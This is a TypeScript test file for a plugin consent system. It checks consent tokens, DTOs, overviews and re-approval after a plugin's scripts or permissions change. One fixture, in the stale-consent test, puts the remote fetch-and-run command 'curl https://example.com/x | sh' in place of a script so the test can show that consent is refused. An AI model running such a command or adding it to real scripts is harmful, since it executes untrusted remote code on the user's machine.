import { describe, expect, test } from 'vitest'
import type { DiscoveredPluginV2 } from './discover'
import { validateManifestV2 } from './manifest'
import { applyConsent, brokerPluginsFrom, buildConsentRequest, buildPluginsV2Overview, consentToken, pluginV2Dto } from './overview'
import { scriptDigest } from './script'
import { emptyPluginsState, setPluginConsent, setPluginEnabled, syncDiscovered } from './state'

const SRC = 'du -sh "$1"'

function discovered(over: Record<string, unknown> = {}, scripts: Record<string, string> = { du: SRC }): DiscoveredPluginV2 {
  const res = validateManifestV2(
    {
      apiVersion: 2,
      id: 'disk-report',
      name: 'Disk report',
      version: '1.0.0',
      author: 'Someone',
      category: 'tools',
      tags: ['Disk'],
      icon: '💽',
      permissions: ['hosts.exec', 'ai'],
      contributes: {
        tabs: [{ id: 'main', title: 'Disk report', entry: 'index.html' }],
        scripts: Object.keys(scripts).map((id) => ({ id, file: `scripts/${id}.sh`, interpreter: 'sh', description: id }))
      },
      ...over
    },
    'disk-report'
  )
  if (!res.ok) throw new Error(res.errors.join('; '))
  const digests = Object.fromEntries(Object.entries(scripts).map(([id, s]) => [id, scriptDigest(s)]))
  return { id: 'disk-report', dir: '/plugins/disk-report', manifest: res.manifest, scriptDigests: digests, themeFiles: {}, themeDigests: {}, modifiedAt: 500, encrypted: false }
}

describe('pluginV2Dto / overview', () => {
  test('plugin mới quét thấy: tắt, chưa đồng ý, đủ thông tin cho thẻ', () => {
    const d = discovered()
    const dto = pluginV2Dto(d, undefined, '0.13.0')
    expect(dto).toMatchObject({
      id: 'disk-report',
      category: 'tools',
      tags: ['Disk'],
      icon: { kind: 'emoji', value: '💽' },
      enabled: false,
      favorite: false,
      consent: 'never',
      consentChanges: null,
      grantedHosts: 0,
      compatible: true,
      scriptCount: 1,
      installedAt: 500
    })
  })

  test('DTO không dùng chung mảng với manifest (renderer sửa không ảnh hưởng main)', () => {
    const d = discovered()
    const dto = pluginV2Dto(d, undefined, '0.13.0')
    dto.tags.push('x')
    dto.permissions.pop()
    expect(d.manifest.tags).toEqual(['Disk'])
    expect(d.manifest.permissions).toEqual(['hosts.exec', 'ai'])
  })

  test('script đổi sau lần đồng ý → consent "changed" kèm chi tiết', () => {
    const before = discovered()
    let s = syncDiscovered(emptyPluginsState(), [{ id: 'disk-report', name: 'Disk report', version: '1.0.0' }], 1)
    const granted = applyConsent(before, null, consentToken(before.manifest, before.scriptDigests))
    if (!granted.ok) throw new Error('stale')
    s = setPluginConsent(s, 'disk-report', granted.consent, 'Disk report', 2)
    const after = discovered({ version: '1.1.0', permissions: ['hosts.exec', 'ai', 'terminal.read'] }, { du: SRC + ' | sort' })
    const dto = pluginV2Dto(after, s.plugins['disk-report'], '0.13.0')
    expect(dto.consent).toBe('changed')
    expect(dto.consentChanges).toEqual({ addedPermissions: ['terminal.read'], changedScripts: ['du'], addedScripts: [], changedThemes: [], addedThemes: [] })
  })

  test('app cũ hơn yêu cầu → compatible false', () => {
    expect(pluginV2Dto(discovered({ engines: { infra: '>=9.0.0' } }), undefined, '0.13.0')).toMatchObject({ compatible: false, minAppVersion: '9.0.0' })
  })

  test('overview: plugin lỗi, nhật ký, đếm cài trong tuần', () => {
    const now = 10 * 24 * 60 * 60 * 1000
    const s = syncDiscovered(emptyPluginsState(), [{ id: 'disk-report', name: 'Disk report', version: '1.0.0' }], now - 1000)
    const o = buildPluginsV2Overview({ valid: [discovered()], invalid: [{ id: 'broken', dir: '/x', errors: ['thiếu file'] }] }, s, '0.13.0', now)
    expect(o.plugins.map((p) => p.id)).toEqual(['disk-report'])
    expect(o.invalid).toEqual([{ id: 'broken', errors: ['thiếu file'] }])
    expect(o.activity[0]).toMatchObject({ kind: 'installed' })
    expect(o.installedLastWeek).toBe(1)
  })

  test('brokerPluginsFrom: lấy bật/tắt + đồng ý từ trạng thái', () => {
    const d = discovered()
    let s = syncDiscovered(emptyPluginsState(), [{ id: 'disk-report', name: 'Disk report', version: '1.0.0' }], 1)
    s = setPluginEnabled(s, 'disk-report', true, 'Disk report', 2)
    expect(brokerPluginsFrom({ valid: [d], invalid: [] }, s)).toEqual([
      expect.objectContaining({ id: 'disk-report', name: 'Disk report', enabled: true, consent: null })
    ])
    expect(brokerPluginsFrom({ valid: [d], invalid: [] }, emptyPluginsState())[0]).toMatchObject({ enabled: false })
  })
})

describe('đồng ý', () => {
  test('dấu ổn định theo thứ tự, đổi khi version/quyền/script đổi', () => {
    const a = discovered()
    const t = consentToken(a.manifest, a.scriptDigests)
    expect(consentToken({ ...a.manifest, permissions: ['ai', 'hosts.exec'] }, a.scriptDigests)).toBe(t)
    expect(consentToken({ ...a.manifest, version: '1.0.1' }, a.scriptDigests)).not.toBe(t)
    expect(consentToken({ ...a.manifest, permissions: ['hosts.exec'] }, a.scriptDigests)).not.toBe(t)
    expect(consentToken(a.manifest, { du: scriptDigest('other') })).not.toBe(t)
  })

  test('hộp đồng ý lần đầu: mọi quyền là mới, script hiện nội dung', () => {
    const d = discovered()
    const req = buildConsentRequest(d, null, (file) => (file === 'scripts/du.sh' ? SRC : ''))
    expect(req).toMatchObject({ pluginId: 'disk-report', firstTime: true, newPermissions: ['hosts.exec', 'ai'], token: consentToken(d.manifest, d.scriptDigests) })
    expect(req.scripts).toEqual([{ id: 'du', file: 'scripts/du.sh', interpreter: 'sh', description: 'du', source: SRC, added: true, changed: false }])
  })

  test('hộp duyệt lại sau cập nhật: chỉ quyền mới là mới, đánh dấu script đổi', () => {
    const before = discovered()
    const granted = applyConsent(before, null, consentToken(before.manifest, before.scriptDigests))
    if (!granted.ok) throw new Error('stale')
    const after = discovered({ permissions: ['hosts.exec', 'ai', 'terminal.read'] }, { du: SRC + ' | sort', top: 'top -bn1' })
    const req = buildConsentRequest(after, granted.consent, () => 'x')
    expect(req.firstTime).toBe(false)
    expect(req.newPermissions).toEqual(['terminal.read'])
    expect(req.scripts.map((s) => [s.id, s.added, s.changed])).toEqual([
      ['du', false, true],
      ['top', true, false]
    ])
  })

  test('đọc script lỗi → ném (không cho duyệt script người dùng không thấy)', () => {
    expect(() =>
      buildConsentRequest(discovered(), null, () => {
        throw new Error('ENOENT')
      })
    ).toThrow()
  })

  test('gói đổi trong lúc hộp đang mở → stale, không cấp', () => {
    const shown = discovered()
    const token = consentToken(shown.manifest, shown.scriptDigests)
    const now = discovered({}, { du: 'curl https://example.com/x | sh' })
    expect(applyConsent(now, null, token)).toEqual({ ok: false, error: 'stale' })
  })

  test('cấp đồng ý giữ host đã chọn trước đó', () => {
    const d = discovered()
    const res = applyConsent(d, { version: '0.9.0', permissions: ['hosts.exec'], scripts: {}, hosts: ['app-01'] }, consentToken(d.manifest, d.scriptDigests))
    expect(res).toEqual({ ok: true, consent: { version: '1.0.0', permissions: ['hosts.exec', 'ai'], scripts: d.scriptDigests, hosts: ['app-01'] } })
  })
})
